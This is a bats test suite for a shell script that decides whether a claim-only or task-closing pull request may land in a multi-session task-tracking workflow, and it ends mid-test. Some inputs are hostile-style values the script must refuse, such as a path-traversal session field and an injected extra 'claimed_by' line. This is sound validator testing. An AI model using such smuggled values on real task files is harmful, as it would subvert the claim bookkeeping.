#!/usr/bin/env bats
# address-pr/scripts/claim-takeover.sh — may our own PR land although the task on
# the default branch is still claimed by someone else? Run with the REAL
# task_claim.sh (`reclaimable --exclude-pr`), from a copy of the skills tree whose
# gh wrapper is the offline repo stub (tests/address_pr_gh_repo.bash).

load test_helper
load address_pr_gh_repo
bats_require_minimum_version 1.5.0

ID=T20000101-000001
TASK="dev/TODO/$ID-thing.md"
OLD=cc1-00000000:aaaaaaaaaaaaaaaa
SHA=1111111111111111111111111111111111111111

setup() {
  ROOT="$(space_skills_root)"
  fake_repo_gh
  isolate_claimant_state
  CLONE="$BATS_TEST_TMPDIR/clone"
  git init -q "$CLONE"
  cd "$CLONE" || return 1
  MINE="$(bash "$ROOT/_session/task_claim.sh" claimant-id)"
  NOW="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
  mkdir -p "$RFX/contents/main/dev/TODO" "$RFX/contents/$SHA/dev/TODO"
  base_file > "$RFX/contents/main/$TASK"
  head_file > "$RFX/contents/$SHA/$TASK"
  jq -n --arg s "$SHA" '{author:{login:"me"},headRefOid:$s,baseRefName:"main",changedFiles:1}' > "$RFX/pr.json"
  echo "[{\"filename\":\"$TASK\",\"status\":\"modified\"}]" > "$RFX/files.json"
  echo '[]' > "$RFX/commits.json"
  echo '[]' > "$RFX/runs.json"
  takeover_pr > "$RFX/prs.json"
}

base_file() {
  cat <<EOF
---
status: In Progress
estimation: 1
description: a thing
claimed_by: $OLD
claimed_role: interactive
---

# $ID: a thing

status: this body line is not a claim field
claimed_by: neither is this one
EOF
}
head_file() { base_file | sed "s/^claimed_by: $OLD\$/claimed_by: $MINE\\nclaimed_takeover_from: $OLD/"; }
takeover_pr() { echo "[{\"number\":12,\"updatedAt\":\"$NOW\",\"headRefName\":\"t20000101-000001-claim\",\"title\":\"claim $ID\",\"body\":\"\"}]"; }
# head_edit <sed-expr>: change the PR head's copy
head_edit() { head_file | sed "$1" > "$RFX/contents/$SHA/$TASK"; }

check() { run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "${CLAIMANT:-$OLD}" "${GATED:-$SHA}"; }
admitted() { check; [ "$status" -eq 0 ] || { echo "refused: $stderr"; return 1; }; }
refused() { check; [ "$status" -eq 1 ] || { echo "admitted ($status) $stderr"; return 1; }; }
reclaimable() { bash "$ROOT/_session/task_claim.sh" reclaimable "$ID" "$@" 2>/dev/null; }

@test "a claim-only takeover of a stale claim is admitted, although the PR itself is fresh activity" {
  admitted
  [ "$(reclaimable --exclude-pr 12)" = reclaimable ]
  # the claim branch is the taker's own work (T20261215-363036), so it is not activity even unexcluded
  [ "$(reclaimable --exclude-pr 99)" = reclaimable ]
  # a takeover PR on a branch that is not a claim branch is still fresh activity unless excluded
  takeover_pr | sed 's/-claim/-takeover/' > "$RFX/prs.json"
  [ "$(reclaimable --exclude-pr 12)" = reclaimable ]
  [ "$(reclaimable --exclude-pr 99)" = live ]
  refute_calls "$RGH_LOG" '^(pr (merge|comment|edit|review)|workflow run|api .*(-X|--method|-f))'
}

@test "reclaimable --exclude-pr reads the default branch and asks for commits of the stale window only" {
  reclaimable --exclude-pr 12 >/dev/null
  assert_calls "$RGH_LOG" "contents/$TASK\\?ref=main"
  assert_calls "$RGH_LOG" 'repos/acme/repo/commits\?sha=main&since=[0-9]{4}-[0-9]{2}-[0-9]{2}T'
  local since cutoff
  since="$(grep -o 'since=[0-9TZ:-]*' "$RGH_LOG" | head -1 | cut -d= -f2)"
  cutoff="$(jq -rn 'now - 48*3600 | todate')"   # the longest window, the alive one
  [ "${since:0:13}" = "${cutoff:0:13}" ]
}

@test "not reclaimable: a recent commit, another active PR, or a live run" {
  echo "[{\"commit\":{\"message\":\"wip ($ID)\"}}]" > "$RFX/commits.json"; refused
  echo '[{"commit":{"message":"unrelated"}}]' > "$RFX/commits.json"; admitted
  jq --arg now "$NOW" '. + [{number:9,updatedAt:$now,headRefName:"t20000101-000001-impl",title:"impl",body:""}]' \
    <<<"$(takeover_pr)" > "$RFX/prs.json"; refused
  jq '. + [{number:9,updatedAt:"2000-01-01T00:00:00Z",headRefName:"t20000101-000001-impl",title:"impl",body:""}]' \
    <<<"$(takeover_pr)" > "$RFX/prs.json"; admitted
  echo '[{"status":"in_progress"}]' > "$RFX/runs.json"; refused
  assert_calls "$RGH_LOG" '^run list --branch t20000101-000001-impl'
}

@test "not reclaimable: a human claimant or a status outside In Progress and Review" {
  base_file | sed "s/^claimed_by: $OLD\$/claimed_by: Alex/" > "$RFX/contents/main/$TASK"
  head_file | sed "s/^claimed_takeover_from: $OLD\$/claimed_takeover_from: Alex/" > "$RFX/contents/$SHA/$TASK"
  CLAIMANT=Alex refused
  base_file | sed 's/^status: In Progress$/status: Design/' > "$RFX/contents/main/$TASK"
  head_file | sed 's/^status: In Progress$/status: Design/' > "$RFX/contents/$SHA/$TASK"
  refused
}

@test "every failed read refuses: nothing fails open" {
  jq '. + [{number:9,updatedAt:"2000-01-01T00:00:00Z",headRefName:"t20000101-000001-impl",title:"impl",body:""}]' \
    <<<"$(takeover_pr)" > "$RFX/prs.json"
  admitted
  local f
  for f in '^repo view' '^api user' '^pr view' 'pulls/12/files' 'contents/dev/TODO\?' "contents/$TASK\\?ref=main" \
           "contents/$TASK\\?ref=$SHA"  '/commits\?' '^pr list'; do
    RGH_FAIL="$f" check
    [ "$status" -eq 1 ] || { echo "a failing '$f' admitted the PR"; return 1; }
  done
  for f in commits.json prs.json runs.json; do
    cp "$RFX/$f" "$RFX/$f.keep"; echo 'garbage' > "$RFX/$f"
    refused || { echo "garbage $f admitted the PR"; return 1; }
    : > "$RFX/$f"
    refused || { echo "an empty answer for $f admitted the PR"; return 1; }
    mv "$RFX/$f.keep" "$RFX/$f"
  done
  for f in commits.json prs.json runs.json; do
    cp "$RFX/$f" "$RFX/$f.keep"; echo '{"message":"Not Found"}' > "$RFX/$f"
    refused || { echo "an error object in $f admitted the PR"; return 1; }
    mv "$RFX/$f.keep" "$RFX/$f"
  done
}

@test "refused: a second file, another file, or an added, removed or renamed task file" {
  jq '.changedFiles = 2' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  echo "[{\"filename\":\"$TASK\",\"status\":\"modified\"},{\"filename\":\"a.sh\",\"status\":\"modified\"}]" > "$RFX/files.json"
  refused
  jq '.changedFiles = 1' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  refused   # the file list disagrees with changedFiles
  local f
  for f in a.sh dev/TODO/T20000101-000002-other.md dev/TODO/T20000101-0000019.md "dev/TODO/$ID-x/y.md" "dev/JOURNAL/$ID-thing.md"; do
    echo "[{\"filename\":\"$f\",\"status\":\"modified\"}]" > "$RFX/files.json"; refused
  done
  for f in added removed renamed changed; do
    echo "[{\"filename\":\"$TASK\",\"status\":\"$f\"}]" > "$RFX/files.json"; refused
  done
}

@test "refused: any change to the body or to a non-claim frontmatter line" {
  head_edit 's/^status: this body line.*/status: In Progress/'; refused
  head_edit 's/^claimed_by: neither.*/claimed_by: someone/'; refused
  head_edit 's/^# T.*/# renamed/'; refused
  head_edit 's/^description: a thing$/description: another/'; refused
  head_edit 's/^estimation: 1$/estimation: 1\ndepends_on: [x]/'; refused
  head_edit '/^estimation: 1$/d'; refused
  { head_file; echo; } > "$RFX/contents/$SHA/$TASK"; refused
  printf '%s' "$(head_file)" > "$RFX/contents/$SHA/$TASK"; refused   # only the final newline differs
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\n  and more/'; refused
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_by: Mallory/'; refused
  head_edit '1d'; refused
}

@test "refused: claim fields that are not what a takeover writes" {
  head_edit "s/^claimed_by: $MINE\$/claimed_by:/"; refused
  head_edit "s/^claimed_by: $MINE\$/claimed_by: cc1-11111111:bbbbbbbbbbbbbbbb/"; refused
  head_edit "s/^claimed_by: $MINE\$/claimed_by: Alex/"; refused
  head_edit '/^claimed_by: cc1/d'; refused
  head_edit 's/^status: In Progress$/status: Done/'; refused
  head_edit '/^status: In Progress$/d'; refused
  head_edit "s/^claimed_takeover_from: .*/claimed_takeover_from: cc1-11111111:bbbbbbbbbbbbbbbb/"; refused
  head_edit '/^claimed_takeover_from:/d'; refused
  head_edit 's/^claimed_role: interactive$/claimed_role: root/'; refused
  head_edit '/^claimed_role: interactive$/d'; refused
  head_edit 's/^claimed_role: interactive$/claimed_role: ccxp\nscheduled: soon/'; refused
  head_edit 's/^claimed_role: interactive$/claimed_role: ccxp\nscheduled: 2026-12-14/'; admitted
}

@test "claimed_session (T20261215-363036): an 8-character session suffix is a claim field, anything else is not" {
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: 1a2b3c4d/'; admitted
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: 1A2B3C4D/'; refused
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session:/'; admitted
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: ..\/..\/x/'; refused
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: 1a2b3c4d\nclaimed_session: 1a2b3c4d/'; refused
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: 1a2b3c4d\n  more/'; refused
  # the old holder's session key may be replaced or dropped
  base_file | sed 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: deadbeef/' > "$RFX/contents/main/$TASK"
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: 1a2b3c4d/'; admitted
  head_file | sed 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: deadbeef/' > "$RFX/contents/$SHA/$TASK"; admitted
  head_edit 's/^claimed_role: interactive$/claimed_role: interactive\nclaimed_session: deadbeef\nclaimed_session: x/'; refused
}

# --- --forced (T20261215-137322): only the reclaimable verdict is skipped -----

check_forced() { run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "${CLAIMANT:-$OLD}" "${GATED:-$SHA}" --forced; }
forced_ok() { check_forced; [ "$status" -eq 0 ] || { echo "refused: $stderr"; return 1; }; }
forced_no() { check_forced; [ "$status" -eq 1 ] || { echo "admitted ($status) $stderr"; return 1; }; }
live_claim() { echo "[{\"commit\":{\"message\":\"wip ($ID)\"}}]" > "$RFX/commits.json"; }

@test "--forced admits the takeover of a claimant that reads live; the plain check refuses it" {
  live_claim
  refused
  forced_ok
  refute_calls "$RGH_LOG" '^(pr (merge|comment|edit|review)|workflow run|api .*(-X|--method|-f))'
}

@test "--forced does not read the reclaimable facts at all" {
  live_claim
  : > "$RGH_LOG"
  forced_ok
  refute_calls "$RGH_LOG" '/commits\?'
  refute_calls "$RGH_LOG" '^run list'
}

@test "--forced still refuses everything else: not ours, not claim-only, a different holder, a moved head" {
  live_claim
  jq '.author.login = "someone"' "$RFX/pr.json" > "$RFX/pr2.json"; mv "$RFX/pr2.json" "$RFX/pr.json"; forced_no
  jq '.author.login = "me"' "$RFX/pr.json" > "$RFX/pr2.json"; mv "$RFX/pr2.json" "$RFX/pr.json"; forced_ok
  head_edit 's/^# T.*/# renamed/'; forced_no
  head_edit 's/^status: this body line.*/status: In Progress/'; forced_no
  head_file > "$RFX/contents/$SHA/$TASK"; forced_ok
  CLAIMANT=cc1-11111111:bbbbbbbbbbbbbbbb forced_no
  GATED=2222222222222222222222222222222222222222 forced_no
  echo "[{\"filename\":\"$TASK\",\"status\":\"added\"}]" > "$RFX/files.json"; forced_no
}

@test "--forced admits a human-assigned holder only when it is the one on the default branch" {
  base_file | sed "s/^claimed_by: $OLD\$/claimed_by: Alex/" > "$RFX/contents/main/$TASK"
  head_file | sed "s/^claimed_takeover_from: $OLD\$/claimed_takeover_from: Alex/" > "$RFX/contents/$SHA/$TASK"
  CLAIMANT=Alex forced_ok
  CLAIMANT=Bob forced_no
}

@test "--forced is only a fifth argument: anything else is a usage error" {
  run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "$OLD" "$SHA" --force
  [ "$status" -eq 1 ]; [[ "$stderr" == *usage* ]]
}

@test "refused: the claimant passed in is not the one on the default branch" {
  CLAIMANT=cc1-11111111:bbbbbbbbbbbbbbbb refused
}

@test "refused: the head is no longer the one the gate read" {
  GATED=2222222222222222222222222222222222222222 refused
  GATED=none refused
}

@test "refused: another author, or a base other than the default branch" {
  jq '.author.login = "alice"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; refused
  jq '.author.login = "me" | .baseRefName = "release/1.0"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; refused
}

@test "reclaimable without --exclude-pr is unchanged: the local file and git log" {
  mkdir -p dev/TODO; base_file > "$TASK"
  echo '[]' > "$RFX/prs.json"
  [ "$(reclaimable)" = reclaimable ]
  refute_calls "$RGH_LOG" '(contents|/commits)'
  run bash "$ROOT/_session/task_claim.sh" reclaimable "$ID" --exclude-pr
  [ "$status" -eq 64 ]
  run bash "$ROOT/_session/task_claim.sh" reclaimable "$ID" --bogus
  [ "$status" -eq 64 ]
}

# --- --free (T20261217-307599): a claim-only PR on a task nobody holds ---------

# the sed ranges stop at the frontmatter: the body has decoy claim lines
free_base() { base_file | sed -e '1,8s/^claimed_by: .*/claimed_by:/' -e '1,8{/^claimed_role:/d;}' -e '1,8s/^status: In Progress$/status: Open/'; }
free_head() { free_base | sed -e "1,8s/^claimed_by:\$/claimed_by: $MINE/" -e '1,8s/^status: Open$/status: In Progress/'; }
free_setup() { free_base > "$RFX/contents/main/$TASK"; free_head > "$RFX/contents/$SHA/$TASK"; }
free_edit() { free_head | sed "$1" > "$RFX/contents/$SHA/$TASK"; }
check_free() { run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "" "${GATED:-$SHA}" --free; }
free_ok() { check_free; [ "$status" -eq 0 ] || { echo "refused: $stderr"; return 1; }; }
free_no() { check_free; [ "$status" -eq 1 ] || { echo "admitted ($status) $stderr"; return 1; }; }

@test "--free admits a claim-only PR on a free task, and reads no reclaimable facts" {
  free_setup
  : > "$RGH_LOG"
  free_ok
  refute_calls "$RGH_LOG" '/commits\?'
  refute_calls "$RGH_LOG" '^run list'
  refute_calls "$RGH_LOG" '^(pr (merge|comment|edit|review)|workflow run|api .*(-X|--method|-f))'
}

@test "--free admits the claim of a task on status Design and a free 'none' holder" {
  free_setup
  free_base | sed 's/^status: Open$/status: Design/' > "$RFX/contents/main/$TASK"
  free_edit 's/^status: In Progress$/status: Design/'; free_ok
  free_base | sed 's/^claimed_by:$/claimed_by: none/' > "$RFX/contents/main/$TASK"; free_ok
}

@test "--free refuses a task another session holds, whatever the PR says" {
  free_setup
  base_file > "$RFX/contents/main/$TASK"
  free_no
  free_base | sed "s/^claimed_by:\$/claimed_by: Alex/" > "$RFX/contents/main/$TASK"; free_no
}

@test "--free refuses: not ours, another base, a second file, a non-modified task file, a moved head" {
  free_setup
  jq '.author.login = "alice"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; free_no
  jq '.author.login = "me" | .baseRefName = "release/1.0"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; free_no
  jq '.baseRefName = "main" | .changedFiles = 2' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  echo "[{\"filename\":\"$TASK\",\"status\":\"modified\"},{\"filename\":\"a.sh\",\"status\":\"modified\"}]" > "$RFX/files.json"; free_no
  jq '.changedFiles = 1' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  local f
  for f in added removed renamed; do echo "[{\"filename\":\"$TASK\",\"status\":\"$f\"}]" > "$RFX/files.json"; free_no; done
  echo "[{\"filename\":\"$TASK\",\"status\":\"modified\"}]" > "$RFX/files.json"; free_ok
  GATED=2222222222222222222222222222222222222222 free_no
}

@test "--free refuses claim fields that are not this clone's plain claim" {
  free_setup
  free_edit "s/^claimed_by: $MINE\$/claimed_by: cc1-11111111:bbbbbbbbbbbbbbbb/"; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by:/"; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by: Alex/"; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $MINE\\nclaimed_takeover_from: $OLD/"; free_no
  free_edit 's/^status: In Progress$/status: Done/'; free_no
  free_edit 's/^status: In Progress$/status: Review/'; free_no
  free_base | sed 's/^status: Open$/status: Review/' > "$RFX/contents/main/$TASK"; free_head | sed 's/^status: In Progress$/status: Review/' > "$RFX/contents/$SHA/$TASK"; free_no
  free_setup; free_ok
}

@test "--free refuses any change beyond the claim fields" {
  free_setup
  free_edit 's/^# T.*/# renamed/'; free_no
  free_edit 's/^description: a thing$/description: another/'; free_no
  free_edit 's/^status: this body line.*/status: In Progress/'; free_no
  free_edit 's/^estimation: 1$/estimation: 1\ndepends_on: [x]/'; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $MINE\\nclaimed_by: Mallory/"; free_no
  free_ok_plain() { :; }
  free_edit 's/^status: In Progress$/status: In Progress\nclaimed_role: ccxp/'; free_ok
  free_edit 's/^status: In Progress$/status: In Progress\nclaimed_session: 1a2b3c4d/'; free_ok
  free_edit 's/^status: In Progress$/status: In Progress\nclaimed_session: nothex/'; free_no
}

@test "--free: every failed read refuses" {
  free_setup
  free_ok
  local f
  for f in '^repo view' '^api user' '^pr view' 'pulls/12/files' "contents/$TASK\\?ref=main" "contents/$TASK\\?ref=$SHA"; do
    RGH_FAIL="$f" check_free
    [ "$status" -eq 1 ] || { echo "a failing '$f' admitted the PR"; return 1; }
  done
}

@test "--free needs an empty claimant; the other modes need a value" {
  free_setup
  run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "$OLD" "$SHA" --free
  [ "$status" -eq 1 ]
  run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "" "$SHA"
  [ "$status" -eq 1 ]
  run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "" "$SHA" --forced
  [ "$status" -eq 1 ]
}

# --- --close (T20261217-307599): our close of a task held by a removed clone ----

JOURNAL="dev/JOURNAL/2026-12-17-$ID-thing.md"
close_holder() { printf '%s:aaaaaaaaaaaaaaaa' "${MINE%%:*}"; }
close_base() { base_file | sed "s/^claimed_by: $OLD\$/claimed_by: $(close_holder)/"; }
close_head() {
  close_base | sed -e '1,8s/^claimed_by: .*/claimed_by:/' -e '1,8s/^claimed_role: .*/claimed_role:/' -e '1,8s/^status: In Progress$/status: Done/' -e 's/^# T.*/# closed notes/'
}
close_setup() {
  mkdir -p "$RFX/contents/$SHA/dev/JOURNAL"
  close_base > "$RFX/contents/main/$TASK"; close_head > "$RFX/contents/$SHA/$JOURNAL"
  rm -f "$RFX/contents/$SHA/$TASK"
  jq '.changedFiles = 1' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  echo "[{\"filename\":\"$JOURNAL\",\"previous_filename\":\"$TASK\",\"status\":\"renamed\"}]" > "$RFX/files.json"
  echo '[]' > "$RFX/prs.json"
}
close_edit() { close_head | sed "$1" > "$RFX/contents/$SHA/$JOURNAL"; }
# the holder's clone is gone: a cache row for a path that no longer exists
close_gone() { mkdir -p "$CLAIMANT_STATE_DIR"; printf '%s\t%s\n' "$(close_holder)" "$BATS_TEST_TMPDIR/removed-clone" >> "$CLAIMANT_STATE_DIR/claimants.tsv"; }
check_close() { run --separate-stderr bash "$ROOT/address-pr/scripts/claim-takeover.sh" 12 "$ID" "${HOLDER:-$(close_holder)}" "${GATED:-$SHA}" --close; }
close_ok() { check_close; [ "$status" -eq 0 ] || { echo "refused: $stderr"; return 1; }; }
close_no() { check_close; [ "$status" -eq 1 ] || { echo "admitted ($status) $stderr"; return 1; }; }

@test "--close admits the journal move of a task whose holder is a stale clone of this machine" {
  close_setup
  close_ok
  refute_calls "$RGH_LOG" '^(pr (merge|comment|edit|review)|workflow run|api .*(-X|--method|-f))'
}

@test "--close admits a removed clone at once, a recent commit notwithstanding; a live one waits" {
  close_setup
  echo "[{\"commit\":{\"message\":\"wip ($ID)\"}}]" > "$RFX/commits.json"
  close_no
  close_gone
  close_ok
}

@test "--close admits a rename-less move: one removed TODO file plus one added journal file" {
  close_setup
  jq '.changedFiles = 2' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  echo "[{\"filename\":\"$TASK\",\"status\":\"removed\"},{\"filename\":\"$JOURNAL\",\"status\":\"added\"}]" > "$RFX/files.json"
  close_ok
}

@test "--close refuses: not ours, another base, a foreign holder or another machine" {
  close_setup
  jq '.author.login = "alice"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; close_no
  jq '.author.login = "me" | .baseRefName = "release/1.0"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; close_no
  jq '.baseRefName = "main"' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  close_ok
  HOLDER=$OLD close_no                      # cc1-00000000: another machine's id
  HOLDER=Alex close_no
  HOLDER="$MINE" close_no                   # our own claim is no takeover
  HOLDER="$(close_holder | sed 's/a*$/bbbbbbbbbbbbbbbb/')" close_no   # not the holder on the default branch
  close_base | sed "s/^claimed_by: .*/claimed_by: Alex/" > "$RFX/contents/main/$TASK"
  HOLDER="Alex" close_no
}

@test "--close refuses a PR with more than the move, or another shape of it" {
  close_setup
  jq '.changedFiles = 2' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  echo "[{\"filename\":\"$JOURNAL\",\"previous_filename\":\"$TASK\",\"status\":\"renamed\"},{\"filename\":\"a.sh\",\"status\":\"modified\"}]" > "$RFX/files.json"; close_no
  echo "[{\"filename\":\"$TASK\",\"status\":\"removed\"},{\"filename\":\"a.sh\",\"status\":\"added\"}]" > "$RFX/files.json"; close_no
  echo "[{\"filename\":\"$TASK\",\"status\":\"removed\"},{\"filename\":\"dev/JOURNAL/$ID-nodate.md\",\"status\":\"added\"}]" > "$RFX/files.json"; close_no
  echo "[{\"filename\":\"$TASK\",\"status\":\"removed\"},{\"filename\":\"dev/JOURNAL/2026-12-17-T20000101-000002-x.md\",\"status\":\"added\"}]" > "$RFX/files.json"; close_no
  jq '.changedFiles = 3' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"; close_no
  jq '.changedFiles = 1' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
  echo "[{\"filename\":\"$JOURNAL\",\"previous_filename\":\"dev/TODO/T20000101-000002-x.md\",\"status\":\"renamed\"}]" > "$RFX/files.json"; close_no
  echo "[{\"filename\":\"$JOURNAL\",\"previous_filename\":\"dev/PARKING/$ID-thing.md\",\"status\":\"renamed\"}]" > "$RFX/files.json"; close_no
  echo "[{\"filename\":\"$JOURNAL\",\"previous_filename\":\"$TASK\",\"status\":\"renamed\"}]" > "$RFX/files.json"; close_ok
}

@test "--close refuses a journal copy that is not Done or still carries a claim field" {
  close_setup
  close_edit 's/^status: Done$/status: In Progress/'; close_no
  close_edit 's/^status: Done$/status: Review/'; close_no
  close_edit "s/^claimed_by:\$/claimed_by: $(close_holder)/"; close_no
  close_edit "s/^claimed_by:\$/claimed_by: $MINE/"; close_no
  close_edit 's/^claimed_role:$/claimed_role: ccxp/'; close_no
  close_edit 's/^status: Done$/status: Done\nclaimed_session: 1a2b3c4d/'; close_no
  close_edit "s/^status: Done\$/status: Done\\nclaimed_takeover_from: $OLD/"; close_no
  close_edit '/^claimed_by:$/d'; close_ok       # an absent claim field is a cleared one
  close_head > "$RFX/contents/$SHA/$JOURNAL"; close_ok
}

@test "--close refuses while another open PR names the task, or the list cannot be read" {
  close_setup
  close_gone
  close_ok
  jq -n --arg now "$NOW" '[{number:9,updatedAt:$now,headRefName:"t20000101-000001-impl",title:"impl",body:""}]' > "$RFX/prs.json"; close_no
  jq -n '[{number:9,updatedAt:"2000-01-01T00:00:00Z",headRefName:"x",title:"other",body:"see T20000101-000001"}]' > "$RFX/prs.json"; close_no
  jq -n '[{number:9,updatedAt:"2000-01-01T00:00:00Z",headRefName:"x",title:"other",body:"unrelated"}]' > "$RFX/prs.json"; close_ok
  echo 'garbage' > "$RFX/prs.json"; close_no
  echo '[]' > "$RFX/prs.json"
  RGH_FAIL='^pr list' check_close; [ "$status" -eq 1 ]
}

@test "--close refuses a task whose status is not In Progress or Review, even for a removed clone" {
  close_setup
  close_gone
  close_ok
  close_base | sed 's/^status: In Progress$/status: Design/' > "$RFX/contents/main/$TASK"; close_no
}

@test "--close: every failed read refuses" {
  close_setup
  close_gone
  close_ok
  local f
  for f in '^repo view' '^api user' '^pr view' 'pulls/12/files' "contents/$TASK\\?ref=main" "contents/dev/JOURNAL/2026-12-17-$ID-thing.md\\?ref=$SHA" '/commits\?' '^pr list'; do
    RGH_FAIL="$f" check_close
    [ "$status" -eq 1 ] || { echo "a failing '$f' admitted the PR"; return 1; }
  done
}

# --- T20261217-895005: the real shapes of the stuck PRs -------------------------

# --free: the head's claim is another clone of this machine whose clone is gone
@test "--free prints this-clone for our own claim, dead-clone for a removed clone of this machine" {
  free_setup
  free_ok; [ "$output" = this-clone ]
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)/"
  free_no
  close_gone
  free_ok; [ "$output" = dead-clone ]
  refute_calls "$RGH_LOG" '^(pr (merge|comment|edit|review)|workflow run|api .*(-X|--method|-f))'
}

@test "--free refuses a holder that is not an ended clone of this machine: unknown, other machine, human, malformed" {
  free_setup
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)/"
  free_no                                   # no cache row: unknown
  close_gone
  free_edit "s/^claimed_by: $MINE\$/claimed_by: cc1-11111111:aaaaaaaaaaaaaaaa/"; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by: Alex/"; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)x/"; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)/"; free_ok
}

@test "--free with a removed clone still refuses extra claim fields and any other change" {
  free_setup; close_gone
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)\\nclaimed_takeover_from: $OLD/"; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)/;s/^description: a thing\$/description: x/"; free_no
  # the decoy claimed_by in the body is not the head's claim
  free_edit "s/^claimed_by: neither is this one\$/claimed_by: $(close_holder)/"; free_no
  free_edit "s/^claimed_by: $MINE\$/claimed_by: $(close_holder)/"; free_ok
}

# --close with the bookkeeping the close writes besides the move
EPIC="dev/EPICS/E1-thing.md"
close_files() { # <extra json objects, comma-led>
  jq -n --arg o "$TASK" --arg n "$JOURNAL" '[{filename:$n,previous_filename:$o,status:"renamed"}]' | jq ". + [$1]" > "$RFX/files.json"
  jq --argjson c "$(jq length "$RFX/files.json")" '.changedFiles = $c' "$RFX/pr.json" > "$RFX/p" && mv "$RFX/p" "$RFX/pr.json"
}
queue_file() { jq -nc --arg p "$1" '{filename:"dev/TODO/queue.md",status:"modified",patch:$p}'; }
epic_file() { jq -nc --arg p "$1" --arg f "$EPIC" '{filename:$f,status:"modified",patch:$p}'; }
STRIKE=$'@@ -1,3 +1,2 @@\n - [T20000101-000002](x.md): other\n-- [T20000101-000001](T20000101-000001-thing.md): a thing\n - [T20000101-000003](y.md): more\n\\ No newline at end of file'

@test "--close admits the move plus the queue strike of the task and the epic link rewrite" {
  close_setup; close_gone
  close_files "$(queue_file "$STRIKE")"; close_ok
  close_files "$(queue_file "$STRIKE"), $(epic_file $'@@ -1 +1 @@\n-- [T20000101-000001](../TODO/T20000101-000001-thing.md) a\n+- [T20000101-000001](../JOURNAL/2026-12-17-T20000101-000001-thing.md) a')"; close_ok
  close_files "$(epic_file $'@@ -1 +1 @@\n-- [T20000101-000001](../TODO/T20000101-000001-thing.md) a\n+- [T20000101-000001](../JOURNAL/x.md) a')"; close_ok
}

@test "--close refuses queue.md or an epic that changes more than the task's own lines" {
  close_setup; close_gone
  close_files "$(queue_file $'@@ -1,2 +1,2 @@\n-- [T20000101-000009](z.md): other task\n-- [T20000101-000001](a.md): a')"; close_no
  close_files "$(queue_file $'@@ -1 +1,2 @@\n- [T20000101-000001](a.md): a\n+- [T20000101-000009](z.md): added')"; close_no
  close_files "$(queue_file $'@@ -1 +1 @@\n-- [T20000101-000001](a.md): a\n+- [T20000101-000001](a.md): a2')"; close_no
  close_files "$(jq -nc '{filename:"dev/TODO/queue.md",status:"modified"}')"; close_no            # no patch: unreadable
  close_files "$(jq -nc --arg p "$STRIKE" '{filename:"dev/TODO/queue.md",status:"added",patch:$p}')"; close_no
  close_files "$(epic_file $'@@ -1 +1 @@\n-- old\n+- new')"; close_no
  close_files "$(epic_file $'@@ -1 +1 @@\n-- [T20000101-000009](a.md) x\n+- [T20000101-000001](../JOURNAL/x.md) a')"; close_no
  close_files "$(jq -nc '{filename:"dev/EPICS/sub/E1.md",status:"modified",patch:"@@ -1 +1 @@\n-T20000101-000001\n+T20000101-000001 x"}')"; close_no
}

@test "--close refuses any other third file, and a file list shorter than the PR says" {
  close_setup; close_gone
  close_files "$(jq -nc '{filename:"a.sh",status:"modified",patch:"@@ -1 +1 @@\n-T20000101-000001\n+x"}')"; close_no
  close_files "$(jq -nc '{filename:"dev/docs/n.md",status:"added",patch:"@@ -0,0 +1 @@\n+T20000101-000001"}')"; close_no
